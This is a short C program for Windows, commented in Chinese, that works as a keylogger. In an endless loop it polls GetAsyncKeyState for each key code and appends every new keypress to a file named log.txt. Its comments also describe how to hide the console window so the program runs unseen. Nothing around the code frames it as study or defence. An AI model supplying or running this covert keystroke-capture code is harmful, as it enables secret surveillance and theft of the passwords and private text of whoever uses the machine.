#include <windows.h>
#include <stdio.h>

void log_key(int key) {
    FILE *fp = fopen("log.txt", "a+"); // 以追加模式開啟檔案
    if (fp == NULL) return;
    
    // 簡單的轉換：將虛擬鍵碼存入檔案
    fprintf(fp, "%c", key);
    fclose(fp);
}

int main() {
    // 隱藏控制台視窗，需連結時使用 -mwindows 參數
    // FreeConsole(); 
    
    while(1) {
        for(int key = 8; key <= 255; key++) {
            // 如果鍵盤按下去且是剛按下的瞬間
            if (GetAsyncKeyState(key) == -32767) {
                log_key(key);
            }
        }
        Sleep(10); // 降低 CPU 使用率
    }
    return 0;
}